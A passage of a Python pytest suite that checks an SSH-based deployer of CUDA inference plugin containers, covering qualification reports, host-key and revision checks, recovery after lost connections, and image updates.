    def reserve(operation, **overrides):
        return store.reserve(
            action="manage_inference_ssh",
            payload={
                "installation_id": inst_id,
                "remote_node_id": r3_node_id,
                "expected_revision": plugins_api.get(inst_id).installation.revision,
                "ssh_host": "10.20.0.88",
                "ssh_port": 22,
                "ssh_username": "yoao",
                "expected_host_key_fingerprint": fp,
                "runtime_mode": "container",
                "operation": operation,
                **overrides,
            },
            requested_by_id=str(uuid.uuid4()),
            requested_by_role="super_admin",
            expected_deployment="ssh-r3",
            expected_runner_id="runner-ssh-r3",
        )

    recovery = {"reconcile_job_id": restart_job["id"]}
    for invalid in (
        {"expected_host_key_fingerprint": f"SHA256:{'Z' * 43}"},
        {"installation_id": str(uuid.uuid4())},
        {"reconcile_job_id": deploy_job["id"]},
    ):
        with pytest.raises(DeployerValidationError):
            reserve("recover", **(recovery | invalid))
    with pytest.raises(DeployerValidationError):
        reserve("recover")
    with pytest.raises(DeployerValidationError):
        reserve("reauth_preflight")
    for op in ("logs", "stop", "uninstall"):
        with pytest.raises(DeployerValidationError):
            reserve(op, **recovery)
    assert creds_seen[-1] == {}
    before = plugins_api.get(inst_id)
    interrupted = reserve("logs")
    store.publish(interrupted["id"])
    assert (
        store.claim_next_job(deployment="ssh-r3", runner_id=runner.runner_id)["id"]
        == interrupted["id"]
    )
    with pytest.raises(DeployerConflict):
        store.acknowledge(restart_job["id"])
    runner.recover(acknowledged=[restart_job["id"]])
    assert [j["id"] for j in store.pending_inspection_jobs(deployment="ssh-r3")] == [
        restart_job["id"]
    ]
    read_job = reserve("logs")
    store.publish(read_job["id"])
    finished = runner.poll_once()
    assert (
        finished["status"] == "succeeded" and finished["result"]["status"] == "disabled"
    )
    assert plugins_api.get(inst_id) == before
    assert (
        json.loads((state_root / inst_id / "receipt.json").read_text())
        == receipt_after_drop
    )
    assert [j["id"] for j in store.pending_inspection_jobs(deployment="ssh-r3")] == [
        restart_job["id"]
    ]
    assert remote_state["stop_calls"] == []
    for p in state_root.rglob("*"):
        if p.is_file():
            assert "paired-priv-key-" not in p.read_text(
                encoding="utf-8", errors="ignore"
            )

    remote_state["cid"] = cid_gen1
    mismatch = reserve("recover", **recovery)
    store.publish(mismatch["id"])
    assert runner.poll_once()["status"] == "failed"
    assert plugins_api.get(inst_id) == before
    remote_state["cid"] = cid_gen2
    rec_job = reserve(resolution, **(recovery if resolution == "recover" else {}))
    store.publish(rec_job["id"])
    rec_done = runner.poll_once()
    assert rec_done is not None and rec_done["status"] == "succeeded", rec_done
    assert not store.pending_inspection_jobs(deployment="ssh-r3")
    if resolution == "stop":
        assert plugins_api.get(inst_id).installation.status == "disabled"
        assert remote_state["stop_calls"] == [("stop", cid_gen2)]
        assert plugins_api.calls.count(("activate", inst_id)) == 1
        return
    assert plugins_api.get(inst_id).installation.status == "active"
    receipt_recovered = json.loads(
        (state_root / inst_id / "receipt.json").read_text(encoding="utf-8")
    )
    assert receipt_recovered["install_job_id"] == deploy_job["id"]
    assert "pending_start_job_id" not in receipt_recovered
    assert receipt_recovered["launch"]["container_id"] == cid_gen2

    plugins_api.calls.clear()
    for stale_op in ("stop", "uninstall"):
        stale_ssh = store.reserve(
            action="manage_inference_ssh",
            payload={
                "installation_id": inst_id,
                "remote_node_id": r3_node_id,
                "expected_revision": rev_v1,
                "expected_launch_identity": {"container_id": cid_gen1},
                "ssh_host": "10.20.0.88",
                "ssh_port": 22,
                "ssh_username": "yoao",
                "expected_host_key_fingerprint": fp,
                "runtime_mode": "container",
                "operation": stale_op,
            },
            requested_by_id=str(uuid.uuid4()),
            requested_by_role="super_admin",
            expected_deployment="ssh-r3",
            expected_runner_id="runner-ssh-r3",
        )
        store.publish(stale_ssh["id"])
        stale_res = runner.poll_once()
        assert stale_res is not None and stale_res["status"] == "failed"
        assert remote_state["stop_calls"] == []
        assert not any(
            c[0] in {"disable", "quiesce", "retire"} for c in plugins_api.calls
        )
        assert plugins_api.get(inst_id).installation.status == "active"


def _build_valid_cuda_lifecycle_report(
    *,
    manifest: PluginManifest,
    image_id: str,
    registry_id: str,
    gpu_resource_id: str,
    gpu_uuid: str,
    driver: str = "580.65",
) -> tuple[dict, str]:
    from yoao.contracts.lifecycle import (
        EVIDENCE_SCHEMA_VERSION,
        memory_cycle_evidence,
        validate_managed_lifecycle_evidence,
    )

    pools_dict = {
        name: pool.model_dump(mode="json") for name, pool in manifest.pools.items()
    }
    versions = {
        "revision": "1",
        "libreyolo": "1.6.0",
        "torch": "2.14.1+cu132",
        "torchvision": "0.29.1+cu132",
        "device": "cuda",
        "cuda_build": "13.2",
        "precision": "fp32",
        "half": "false",
        "amp": "false",
        "tf32": "false",
        "plugin_id": manifest.plugin_id,
        "plugin_version": manifest.version,
        "artifact": manifest.artifact,
        "asset_manifest_sha256": manifest.asset_manifest_sha256,
        "registry_id": registry_id,
        "gpu_resource_id": gpu_resource_id,
        "driver_version": driver,
    }
    cycles = [
        memory_cycle_evidence(
            cycle=i,
            generation=str(i * 2),
            context_samples_mb=[100] * 5,
            loaded_samples_mb=[1100] * 3,
            unloaded_samples_mb=[120] * 5,
        )
        for i in (1, 2)
    ]
    report = validate_managed_lifecycle_evidence(
        {
            "schema_version": EVIDENCE_SCHEMA_VERSION,
            "backend_name": manifest.plugin_id,
            "generated_at": "2026-12-19T00:00:00Z",
            "passed": True,
            "blockers": [],
            "deployment": {
                "git_commit": "a" * 40,
                "image_id": image_id,
                "runtime_versions": versions,
                "pool_topology": {
                    "registry_id": registry_id,
                    "gpu_resource_id": gpu_resource_id,
                    "pools": pools_dict,
                },
            },
            "artifacts": [
                {
                    "kind": kind,
                    "name": kind,
                    "size_bytes": 1,
                    "sha256": "a" * 64,
                    "approval_ref": "通过",
                }
                for kind in ("weight", "fixture")
            ],
            "gpu": {
                "uuid": gpu_uuid,
                "total_memory_mb": 24576,
                "driver_version": driver,
                "runtime_version": "13.2",
                "visible_device_count": 1,
            },
            "cycles": cycles,
            "contract_checks": dict.fromkeys(
                (
                    "managed_lifecycle_advertised",
                    "real_inference",
                    "provider_or_device_gpu",
                    "busy_unload_rejected",
                    "cancel_accounting",
                    "stale_generation_rejected",
                    "token_replay_rejected",
                    "partial_headers_rejected",
                    "full_cleanup",
                ),
                True,
            ),
            "final_residency": {
                "state": "unloaded",
                "gpu_loaded": False,
                "evictable": False,
                "draining": False,
                "active_requests": 0,
                "builders": 0,
                "borrowers": 0,
                "generation": "1",
                "boot_id": "ssh-boot-1",
                "lifecycle_gate": "enforce",
                "control_epoch": "1",
                "identity": {
                    "audience": "aap-gpu-lifecycle",
                    "backend_registry_id": registry_id,
                    "gpu_resource_id": gpu_resource_id,
                },
                "pools": {
                    name: {
                        "resident": False,
                        "device": "cuda:0",
                        "provider": "CUDAExecutionProvider",
                    }
                    for name in pools_dict
                },
            },
            "runtime_ephemera_clean": True,
        }
    )
    canon = json.dumps(
        report,
        sort_keys=True,
        separators=(",", ":"),
        ensure_ascii=True,
        allow_nan=False,
    ).encode("utf-8")
    return report, hashlib.sha256(canon).hexdigest()


def test_uv_gpu_qualification_binds_live_process_and_checks_both_releases():
    from app.services.plugin_installation_observation import (
        PluginObservationRejected,
        _verify_uv_gpu,
    )
    from yoao.contracts.inference.plugin import (
        PluginProcessLaunchReceipt,
        PluginResourceBinding,
    )

    manifest = PluginManifest.model_validate(
        {
            **_sample_manifest_dict(
                execution_mode="uv_venv", device="cuda", lockfile_sha256="b" * 64
            ),
            "asset_manifest_sha256": "a" * 64,
        }
    )
    gpu = "GPU-11111111-2222-3333-4444-555555555555"
    receipt = PluginProcessLaunchReceipt(
        installation_id=uuid.uuid4(),
        registry_id=uuid.uuid4(),
        pid=3210,
        pgid=3210,
        start_ticks="1001",
        python_executable="/srv/venv/bin/python",
        venv_path="/srv/venv",
        entrypoint=manifest.entrypoint,
        lockfile_sha256=manifest.lockfile_sha256,
        entrypoint_sha256="c" * 64,
        resource=PluginResourceBinding(
            gpu_resource_id=f"ssh:node/{gpu}",
            physical_gpu_uuid=gpu,
            logical_device="cuda:0",
        ),
    )
    report = {
        "boot_id": "boot-1",
        "pid": receipt.pid,
        "gpu_uuid": gpu,
        "driver_version": "580.65",
        "resource_id": receipt.resource.gpu_resource_id,
        "installation_id": str(receipt.installation_id),
        "registry_id": str(receipt.registry_id),
        "lockfile_sha256": "b" * 64,
        "asset_manifest_sha256": "a" * 64,
        "cycles": [[100, 200, 110], [110, 210, 110]],
    }
    gpu_info = {"driver_version": "580.65", "uuid_source": "observed"}
    args = (receipt, manifest, gpu_info, {"driver_version": "580.65"}, "boot-1")
    _verify_uv_gpu(*args, report)
    _verify_uv_gpu(*args, {**report, "pid": 2}, sandbox_pid=2)
    with pytest.raises(PluginObservationRejected):
        _verify_uv_gpu(*args, report, sandbox_pid=2)
    with pytest.raises(PluginObservationRejected):
        _verify_uv_gpu(*args, {**report, "pid": 2})
    for changed in (
        {"boot_id": "previous"},
        {"pid": 3211},
        {"driver_version": "570.50"},
        {"gpu_uuid": "other"},
        {"registry_id": str(uuid.uuid4())},
        {"installation_id": str(uuid.uuid4())},
        {"resource_id": "local/other"},
        {"lockfile_sha256": "d" * 64},
        {"asset_manifest_sha256": "f" * 64},
        {"cycles": []},
        {"cycles": [[100, 200, 100], [100, 200, 111]]},
        {"cycles": [[100, 200, 100], [100, 100, 100]]},
        {"cycles": [[100, 200, 100], [False, 200, 100]]},
        {"cycles": [[0, 200, 0], [100_000_000, 200_000_000, 100_000_000]]},
    ):
        with pytest.raises(PluginObservationRejected):
            _verify_uv_gpu(*args, {**report, **changed})
    with pytest.raises(PluginObservationRejected):
        _verify_uv_gpu(*args, None)


def test_remote_cuda_qualification_protocol_and_real_platform_activation_verification(
    monkeypatch: pytest.MonkeyPatch,
) -> None:
    """R4: Remote CUDA containers run isolated qualification and pass/fail real platform verify_qualification checks."""
    from app.services.plugin_installation_observation import (
        PluginObservationRejected,
        verify_qualification,
    )
    from yoao.contracts.inference.plugin import (
        PluginInstallation,
        PluginInstallationResponse,
        PluginLaunchReceipt,
        PluginLifecycleQualification,
        PluginResourceBinding,
    )
    from yoao.contracts.protocol_v2.lifecycle import (
        BackendResidency,
        BoundLifecycleIdentity,
        LifecycleGate,
        LifecycleState,
        PoolResidency,
    )

    ssh_mod = plugin_ssh_deployer
    inst_uuid = uuid.uuid4()
    reg_uuid = uuid.uuid4()
    gpu_uuid = "GPU-11111111-2222-3333-4444-555555555555"
    gpu_res_id = f"ssh:10.20.0.88/{gpu_uuid}"
    pinned_img = f"ghcr.io/yoao-labs/libreyolo-cuda@sha256:{'c' * 64}"
    img_id = f"sha256:{'d' * 64}"
    manifest_dict = _sample_manifest_dict(artifact=pinned_img)
    manifest_dict["resource"] = {
        "device": "cuda",
        "memory_mb": 2048,
        "gpu_memory_mb": 1024,
    }
    manifest = PluginManifest.model_validate(manifest_dict)

    valid_report, valid_sha = _build_valid_cuda_lifecycle_report(
        manifest=manifest,
        image_id=img_id,
        registry_id=str(reg_uuid),
        gpu_resource_id=gpu_res_id,
        gpu_uuid=gpu_uuid,
    )

    seen_cmds: list[str] = []
    written_files: dict[str, bytes] = {}

    def fake_exec(client, cmd: str, *, timeout: float = 30.0):
        seen_cmds.append(cmd)
        if "mkdir -p -m 0700" in cmd and "realpath" in cmd:
            return (
                0,
                f"/home/yoao/.local/share/yoao/plugins/instances/{inst_uuid}\n",
                "",
            )
        if cmd == "id -u && id -g":
            return 0, "1000\n1000\n", ""
        if "docker run --rm --network none" in cmd:
            assert f"--gpus device={gpu_uuid}" in cmd
            assert "--cap-drop ALL" in cmd
            assert "--security-opt no-new-privileges:true" in cmd
            return 0, "qualification ok\n", ""
        if "report.json" in cmd and "cat " in cmd:
            return 0, json.dumps(valid_report), ""
        if "docker inspect --format '{{.Id}}'" in cmd:
            return 1, "", "No such container"
        if "docker run -d" in cmd:
            assert f"--gpus device={gpu_uuid}" in cmd
            assert "/var/lib/yoao-plugin-qualification/report.json:ro" in cmd
            return 0, "e" * 64 + "\n", ""
        if (
            "docker inspect --format '{{.Id}}|{{.Image}}|{{.State.Running}}|{{.State.StartedAt}}'"
            in cmd
        ):
            return 0, f"{'e' * 64}|{img_id}|true|2026-12-19T00:00:00Z\n", ""
        return 0, "", ""

    monkeypatch.setattr(ssh_mod, "_exec_fixed", fake_exec)
    monkeypatch.setattr(
        ssh_mod,
        "_write_remote_private_file",
        lambda _c, path, content, mode=0o600: written_files.__setitem__(path, content),
    )

    q_out = ssh_mod.run_remote_qualification(
        object(),
        installation_id=str(inst_uuid),
        registry_id=str(reg_uuid),
        image_ref=pinned_img,
        image_id=img_id,
        qualification_command=["python", "-m", "plugin.qualify"],
        gpu_uuid=gpu_uuid,
        gpu_resource_id=gpu_res_id,
        manifest=manifest,
        cpus=2.0,
        memory_mb=2048,
    )
    assert q_out["sha256"] == valid_sha
    assert any(p.endswith("/qualification.json") for p in written_files)

    facts = ssh_mod.RemoteHostFacts(
        os_name="linux",
        arch="x86_64",
        docker_available=True,
        nvidia_container_runtime_available=True,
        uv_available=True,
        free_disk_mb=50000,
        gpus=[{"physical_gpu_uuid": gpu_uuid, "name": "RTX", "memory_mb": 24576}],
        nvidia_driver_version="580.65",
        port_in_use=False,
        host_boot_id="ssh-gpu-boot-1",
    )
    with pytest.raises(ssh_mod.SshDeployError, match="资格报告"):
        ssh_mod.deploy_remote_container(
            object(),
            installation_id=str(inst_uuid),
            image_ref=pinned_img,
            expected_image_id=img_id,
            host_port=18910,
            gpu_uuid=gpu_uuid,
            gpu_resource_id=gpu_res_id,
            manifest=manifest,
            facts=facts,
        )

    launched = ssh_mod.deploy_remote_container(
        object(),
        installation_id=str(inst_uuid),
        image_ref=pinned_img,
        expected_image_id=img_id,
        host_port=18910,
        gpu_uuid=gpu_uuid,
        gpu_resource_id=gpu_res_id,
        manifest=manifest,
        qualification_sha256=q_out["sha256"],
        qualification_report=q_out["report"],
        facts=facts,
    )
    assert launched["container_id"] == "e" * 64
    meta_bytes = next(
        v for k, v in written_files.items() if k.endswith("/launch-meta.json")
    )
    assert json.loads(meta_bytes.decode("utf-8"))["qualification_sha256"] == valid_sha

    binding = PluginResourceBinding(
        gpu_resource_id=gpu_res_id,
        physical_gpu_uuid=gpu_uuid,
        logical_device="cuda:0",
    )
    inst_resp = PluginInstallationResponse(
        registry_id=reg_uuid,
        installation=PluginInstallation(
            installation_id=inst_uuid,
            execution_mode="container",
            status="prepared",
            revision=1,
            manifest=manifest,
            resource=binding,
        ),
    )
    receipt = PluginLaunchReceipt(
        installation_id=inst_uuid,
        registry_id=reg_uuid,
        artifact=pinned_img,
        image_id=img_id,
        container_id="e" * 64,
        resource=binding,
    )
    health = {
        "gpu_info": {
            "uuid": gpu_uuid,
            "driver_version": "580.65",
            "total_memory_mb": 24576,
        }
    }
    setup = {
        "runtime_info": {
            "driver_version": "580.65",
            "total_memory_mb": 24576,
            "cuda_build": "13.2",
            "runtime_versions": valid_report["deployment"]["runtime_versions"],
        }
    }
    residency = BackendResidency(
        state=LifecycleState.UNLOADED,
        gpu_loaded=False,
        active_requests=0,
        builders=0,
        borrowers=0,
        draining=False,
        evictable=False,
        generation="1",
        pools={
            name: PoolResidency(
                resident=False, device="cuda:0", provider="CUDAExecutionProvider"
            )
            for name in manifest.pools
        },
        boot_id="ssh-boot-1",
        lifecycle_gate=LifecycleGate.ENFORCE,
        control_epoch="1",
        identity=BoundLifecycleIdentity(
            backend_registry_id=str(reg_uuid),
            gpu_resource_id=gpu_res_id,
        ),
    )
    good_qual = PluginLifecycleQualification(
        report=q_out["report"], sha256=q_out["sha256"]
    )

    verify_qualification(inst_resp, receipt, good_qual, health, setup, residency)

    with pytest.raises(PluginObservationRejected, match="required"):
        verify_qualification(inst_resp, receipt, None, health, setup, residency)

    with pytest.raises(ValueError, match="digest mismatch"):
        PluginLifecycleQualification(report=q_out["report"], sha256="0" * 64)
    bad_sha_qual = PluginLifecycleQualification.model_construct(
        report=q_out["report"], sha256="0" * 64
    )
    with pytest.raises(PluginObservationRejected):
        verify_qualification(inst_resp, receipt, bad_sha_qual, health, setup, residency)

    wrong_gpu_report, wrong_gpu_sha = _build_valid_cuda_lifecycle_report(
        manifest=manifest,
        image_id=img_id,
        registry_id=str(reg_uuid),
        gpu_resource_id=gpu_res_id,
        gpu_uuid="GPU-99999999-2222-3333-4444-555555555555",
    )
    with pytest.raises(PluginObservationRejected):
        verify_qualification(
            inst_resp,
            receipt,
            PluginLifecycleQualification(report=wrong_gpu_report, sha256=wrong_gpu_sha),
            health,
            setup,
            residency,
        )

    swapped_img_report, swapped_img_sha = _build_valid_cuda_lifecycle_report(
        manifest=manifest,
        image_id=f"sha256:{'f' * 64}",
        registry_id=str(reg_uuid),
        gpu_resource_id=gpu_res_id,
        gpu_uuid=gpu_uuid,
    )
    with pytest.raises(PluginObservationRejected):
        verify_qualification(
            inst_resp,
            receipt,
            PluginLifecycleQualification(
                report=swapped_img_report, sha256=swapped_img_sha
            ),
            health,
            setup,
            residency,
        )

    replayed_report, replayed_sha = _build_valid_cuda_lifecycle_report(
        manifest=manifest,
        image_id=img_id,
        registry_id=str(uuid.uuid4()),
        gpu_resource_id=gpu_res_id,
        gpu_uuid=gpu_uuid,
    )
    with pytest.raises(PluginObservationRejected):
        verify_qualification(
            inst_resp,
            receipt,
            PluginLifecycleQualification(report=replayed_report, sha256=replayed_sha),
            health,
            setup,
            residency,
        )


@pytest.mark.parametrize("lose_launch", [False, True])
def test_runner_ssh_cuda_install_restart_reuse_and_reconcile_pass_qualification(
    tmp_path: Path,
    monkeypatch: pytest.MonkeyPatch,
    lose_launch: bool,
    record_testsuite_property,
) -> None:
    """R4: Runner executes remote CUDA qualification on install, reuses matching evidence on restart/reconcile, and never activates CUDA without qualification."""
    ops_dir = tmp_path / "ops"
    state_root = tmp_path / "state"
    state_root.mkdir(mode=0o700, exist_ok=True)
    store = PluginDeployJobStore(ops_dir)
    plugins_api = _FakePluginsApi()
    fp = f"SHA256:{'B' * 43}"
    gpu_uuid = "GPU-11111111-2222-3333-4444-555555555555"
    pinned_img = f"ghcr.io/yoao-labs/libreyolo-cuda@sha256:{'c' * 64}"
    img_id = f"sha256:{'d' * 64}"
    manifest_dict = _sample_manifest_dict(artifact=pinned_img)
    manifest_dict["resource"] = {
        "device": "cuda",
        "memory_mb": 2048,
        "gpu_memory_mb": 1024,
    }
    manifest = PluginManifest.model_validate(manifest_dict)

    facts = plugin_ssh_deployer.RemoteHostFacts(
        os_name="linux",
        arch="x86_64",
        docker_available=True,
        nvidia_container_runtime_available=True,
        uv_available=True,
        free_disk_mb=50000,
        gpus=[{"physical_gpu_uuid": gpu_uuid, "name": "RTX", "memory_mb": 24576}],
        nvidia_driver_version="580.65",
        port_in_use=False,
        host_boot_id="ssh-gpu-boot-2",
    )

    qual_runs: list[str] = []
    activated_quals: list[object] = []
    deploy_quals: list[str | None] = []

    def _fake_run_qual(
        client,
        *,
        installation_id,
        registry_id,
        image_ref,
        image_id,
        gpu_uuid,
        gpu_resource_id,
        manifest,
        **kw,
    ):
        qual_runs.append(installation_id)
        rep, sha = _build_valid_cuda_lifecycle_report(
            manifest=manifest,
            image_id=image_id,
            registry_id=registry_id,
            gpu_resource_id=gpu_resource_id,
            gpu_uuid=gpu_uuid,
            driver=facts.nvidia_driver_version,
        )
        return {
            "report": rep,
            "sha256": sha,
            "image_id": image_id,
            "gpu_uuid": gpu_uuid,
            "registry_id": registry_id,
            "artifact": image_ref,
            "remote_qualification_path": f"/home/yoao/.local/share/yoao/plugins/instances/{installation_id}/qualification.json",
        }

    def _fake_deploy_remote(*a, **kw):
        deploy_quals.append(kw.get("qualification_sha256"))
        assert kw.get("qualification_sha256") is not None
        assert kw.get("qualification_report") is not None
        if lose_launch:
            on_disk = store.read(f"{kw['job_id']}.json")
            assert on_disk["phase"] == "activating"
            raise ConnectionError("lost SSH after docker run")
        return {
            "container_id": "1" * 64,
            "image_id": img_id,
            "host_boot_id": "ssh-gpu-boot-2",
        }

    def _fake_manage_remote(client, *, operation: str, restart_spec=None, **kw):
        if operation == "restart":
            assert restart_spec is not None and restart_spec.get("qualification_sha256")
            if len(qual_runs) > 1:
                raise ConnectionError("SSH disconnected after restart")
            return {
                "container_id": "2" * 64,
                "image_id": img_id,
                "host_boot_id": "ssh-gpu-boot-2",
            }
        return {"ok": True}

    orig_activate = plugins_api.activate

    def _checking_activate(inst_id: str, req):
        assert req.qualification is not None, (
            "CUDA container activate must carry qualification"
        )
        activated_quals.append(req.qualification.sha256)
        return orig_activate(inst_id, req)

    plugins_api.activate = _checking_activate  # type: ignore[method-assign]

    monkeypatch.setattr(
        plugin_ssh_deployer, "inspect_remote_host", lambda *a, **k: facts
    )
    monkeypatch.setattr(
        plugin_ssh_deployer, "validate_remote_host_preflight", lambda *a, **k: None
    )
    monkeypatch.setattr(
        plugin_ssh_deployer,
        "ensure_remote_image",
        lambda *a, **k: plugin_ssh_deployer.ImageTransferReport(
            strategy="reused_existing",
            ssh_bytes_transferred=0,
            verified_image_id=img_id,
            verified_arch="amd64",
            verified_digest="c" * 64,
            image_target=pinned_img,
        ),
    )
    monkeypatch.setattr(
        plugin_ssh_deployer,
        "inspect_remote_plugin_image",
        lambda *a, **k: {
            "manifest": manifest,
            "image_id": img_id,
            "qualification_command": ["python", "-m", "plugin.qualify"],
        },
    )
    monkeypatch.setattr(plugin_ssh_deployer, "run_remote_qualification", _fake_run_qual)
    monkeypatch.setattr(
        plugin_ssh_deployer, "deploy_remote_container", _fake_deploy_remote
    )
    monkeypatch.setattr(
        plugin_ssh_deployer, "manage_remote_instance", _fake_manage_remote
    )
    monkeypatch.setattr(
        plugin_ssh_deployer,
        "verify_remote_instance_identity",
        lambda *a, **k: {"ok": True, "container_id": "1" * 64},
    )

    def inspect_launch(cmd, _client):
        if lose_launch:
            raise ConnectionError("SSH unavailable for cleanup")
        if "docker inspect" in cmd:
            return (
                0,
                f"{'3' * 64}|{img_id}|true|{reconcile_job_id}|{inst_id}|{plugins_api.get(inst_id).registry_id}",
                "",
            )
        return 1, "", ""

    r4_node_id = str(uuid.uuid4())
    runner = runner_mod.PluginDeployerRunner(
        deployment="ssh-r4",
        api_url="http://127.0.0.1:8000",
        store=store,
        state_root=state_root,
        allowed_image_hosts=["ghcr.io"],
        docker_network="yoao-plugins",
        allowed_ports=[18230],
        api_client=SimpleNamespace(plugins=plugins_api),
        runtime=SimpleNamespace(),
        ssh_credential_consumer=lambda nid, **kw: {
            "remote_node_id": nid,
            "auth_method": "private_key",
            "ssh_private_key": f"paired-r4-key-{nid}",
        },
        ssh_client_factory=lambda **kw: _FakeSshClient(inspect_launch),
        remote_endpoint_prober=lambda h, p, tok: (
            {"ready": True, "device": "cuda", "gpu_info": {"device_uuid": gpu_uuid}},
            {},
        ),
        retirement_checker=lambda _id: None,
        runner_id="runner-ssh-r4",
    )
    runner.write_heartbeat()

    j_install = store.reserve(
        action="deploy_inference_ssh",
        payload={
            "name": "libreyolo-ssh-cuda",
            "image": pinned_img,
            "remote_node_id": r4_node_id,
            "ssh_host": "10.20.0.88",
            "ssh_port": 22,
            "ssh_username": "yoao",
            "expected_host_key_fingerprint": fp,
            "runtime_mode": "container",
            "host_port": 18230,
            "cpus": 2,
            "gpu_uuid": gpu_uuid,
            "source_tier": "official",
        },
        requested_by_id=str(uuid.uuid4()),
        requested_by_role="super_admin",
        expected_deployment="ssh-r4",
        expected_runner_id="runner-ssh-r4",
    )
    store.publish(j_install["id"])
    res_install = runner.poll_once()
    if lose_launch:
        record_testsuite_property("cuda_lost_launch", j_install["id"])
        assert res_install["status"] == "failed" and res_install["requires_inspection"]
        assert (
            res_install["phase"] == "activating"
            and "lost SSH after docker run" in res_install["error"]
        )
        assert len(qual_runs) == 1 and not activated_quals
        assert plugins_api.get(qual_runs[0]).installation.status == "prepared"
        runner.recover()
        assert store.read(f"{j_install['id']}.json")["requires_inspection"]
        return
    assert res_install is not None and res_install["status"] == "succeeded", (
        res_install.get("error") if res_install else None
    )
    inst_id = res_install["result"]["installation_id"]
    assert len(qual_runs) == 1
    assert len(activated_quals) == 1
    assert (state_root / inst_id / "qualification.json").is_file()

    j_restart = store.reserve(
        action="manage_inference_ssh",
        payload={
            "installation_id": inst_id,
            "remote_node_id": r4_node_id,
            "expected_revision": plugins_api.get(inst_id).installation.revision,
            "ssh_host": "10.20.0.88",
            "ssh_port": 22,
            "ssh_username": "yoao",
            "expected_host_key_fingerprint": fp,
            "runtime_mode": "container",
            "operation": "restart",
        },
        requested_by_id=str(uuid.uuid4()),
        requested_by_role="super_admin",
        expected_deployment="ssh-r4",
        expected_runner_id="runner-ssh-r4",
    )
    store.publish(j_restart["id"])
    res_restart = runner.poll_once()
    assert res_restart is not None and res_restart["status"] == "succeeded", (
        res_restart.get("error") if res_restart else None
    )
    assert len(qual_runs) == 1, (
        "Restart with matching identity should reuse persisted qualification"
    )
    assert len(activated_quals) == 2 and activated_quals[0] == activated_quals[1]

    from dataclasses import replace

    def submit(operation, **extra):
        item = store.reserve(
            action="manage_inference_ssh",
            payload={
                **j_restart["payload"],
                "operation": operation,
                "expected_revision": plugins_api.get(inst_id).installation.revision,
                **extra,
            },
            requested_by_id=str(uuid.uuid4()),
            requested_by_role="super_admin",
            expected_deployment="ssh-r4",
            expected_runner_id="runner-ssh-r4",
        )
        store.publish(item["id"])
        return runner.poll_once()

    facts = replace(facts, nvidia_driver_version="590.10")
    interrupted = submit("restart")
    reconcile_job_id = interrupted["id"]
    assert interrupted["requires_inspection"] and len(qual_runs) == 2
    assert len(activated_quals) == 2
    report_path = state_root / inst_id / "qualification.json"
    good_report = report_path.read_bytes()
    assert json.loads(good_report)["gpu"]["driver_version"] == "590.10"
    report_path.unlink()
    missing = submit("recover", reconcile_job_id=reconcile_job_id)
    assert missing["status"] == "failed" and "资格报告" in missing["error"]
    report_path.write_bytes(good_report)
    facts = replace(facts, nvidia_driver_version="591.20")
    drift = submit("recover", reconcile_job_id=reconcile_job_id)
    assert drift["status"] == "failed" and "资格报告" in drift["error"]
    assert len(activated_quals) == 2
    facts = replace(facts, nvidia_driver_version="590.10")
    recovered = submit("recover", reconcile_job_id=reconcile_job_id)
    assert recovered["status"] == "succeeded", recovered
    assert len(activated_quals) == 3 and activated_quals[-1] != activated_quals[0]
    cand_img = f"ghcr.io/yoao-labs/libreyolo-cuda@sha256:{'e' * 64}"
    cand_img_id = f"sha256:{'f' * 64}"
    cand_manifest_dict = _sample_manifest_dict(artifact=cand_img)
    cand_manifest_dict["version"] = "1.0.1"
    cand_manifest_dict["resource"] = {
        "device": "cuda",
        "memory_mb": 2048,
        "gpu_memory_mb": 1024,
    }
    cand_manifest = PluginManifest.model_validate(cand_manifest_dict)

    monkeypatch.setattr(
        plugin_ssh_deployer,
        "ensure_remote_image",
        lambda *a, **k: plugin_ssh_deployer.ImageTransferReport(
            strategy="reused_existing",
            ssh_bytes_transferred=0,
            verified_image_id=cand_img_id,
            verified_arch="amd64",
            verified_digest="e" * 64,
            image_target=cand_img,
        ),
    )
    monkeypatch.setattr(
        plugin_ssh_deployer,
        "inspect_remote_plugin_image",
        lambda *a, **k: {
            "manifest": cand_manifest,
            "image_id": cand_img_id,
            "qualification_command": ["python", "-m", "plugin.qualify"],
        },
    )

    monkeypatch.setattr(
        runner.transport,
        "check_retirement_eligibility",
        lambda *a, **kw: {
            "eligible": True,
            "installation_id": a[0] if a else kw.get("installation_id"),
        },
    )
    monkeypatch.setattr(
        runner.transport,
        "check_installation_in_flight",
        lambda *a, **kw: {
            "idle": True,
            "in_flight_jobs": 0,
            "installation_id": a[0] if a else kw.get("installation_id"),
        },
    )
    monkeypatch.setattr(
        runner.transport,
        "run_candidate_fixed_sample_smoke",
        lambda *a, **kw: {"ok": True, "liveness_ok": True, "fixed_sample_ok": True},
    )
    monkeypatch.setattr(
        runner.transport,
        "cutover_plugin_installation",
        lambda *a, **kw: {
            "committed": True,
            "already_committed": False,
            "job_id": kw.get("job_id"),
            "previous_status": "disabled",
            "previous_retired": False,
        },
    )
    monkeypatch.setattr(
        runner.transport,
        "get_cutover_status",
        lambda *a, **kw: {"committed": True, "evidence_consistent": True},
    )
    j_update = store.reserve(
        action="update_inference_plugin",
        payload={
            "installation_id": inst_id,
            "expected_revision": plugins_api.get(inst_id).installation.revision,
            "candidate_image": cand_img,
            "target_version": "1.0.1",
            "update_strategy": "drain_and_replace",
            "confirm_interruption": True,
            "remote_node_id": r4_node_id,
            "ssh_host": "10.20.0.88",
            "ssh_port": 22,
            "ssh_username": "yoao",
            "expected_host_key_fingerprint": fp,
            "runtime_mode": "container",
        },
        requested_by_id=str(uuid.uuid4()),
        requested_by_role="super_admin",
        expected_deployment="ssh-r4",
        expected_runner_id="runner-ssh-r4",
    )
    store.publish(j_update["id"])
    res_update = runner.poll_once()
    assert res_update is not None and res_update["status"] == "succeeded", (
        res_update.get("error") if res_update else None
    )
    assert len(qual_runs) == 3, (
        "Candidate update must run fresh qualification for new image/registry"
    )
    assert len(activated_quals) == 4
    assert activated_quals[3] != activated_quals[0], (
        "Candidate qualification must be freshly bound, not replayed"
    )


def test_remote_gpu_qualification_overrides_container_entrypoint_with_command_head(
    monkeypatch,
) -> None:
    """Regression for live R4 bug: remote GPU qualification must pass --entrypoint <cmd[0]>
    so container images with a fixed ENTRYPOINT do not invoke the server instead of the check command.
    """
    captured_cmds: list[str] = []

    def _handler(cmd: str, _client: _FakeSshClient) -> tuple[int, str, str]:
        captured_cmds.append(cmd)
        if "realpath" in cmd:
            return 0, "/home/tyjt/.local/share/yoao/plugins/instances/inst-r4\n", ""
        if "id -u" in cmd:
            return 0, "1000\n1000\n", ""
        if "docker run" in cmd:
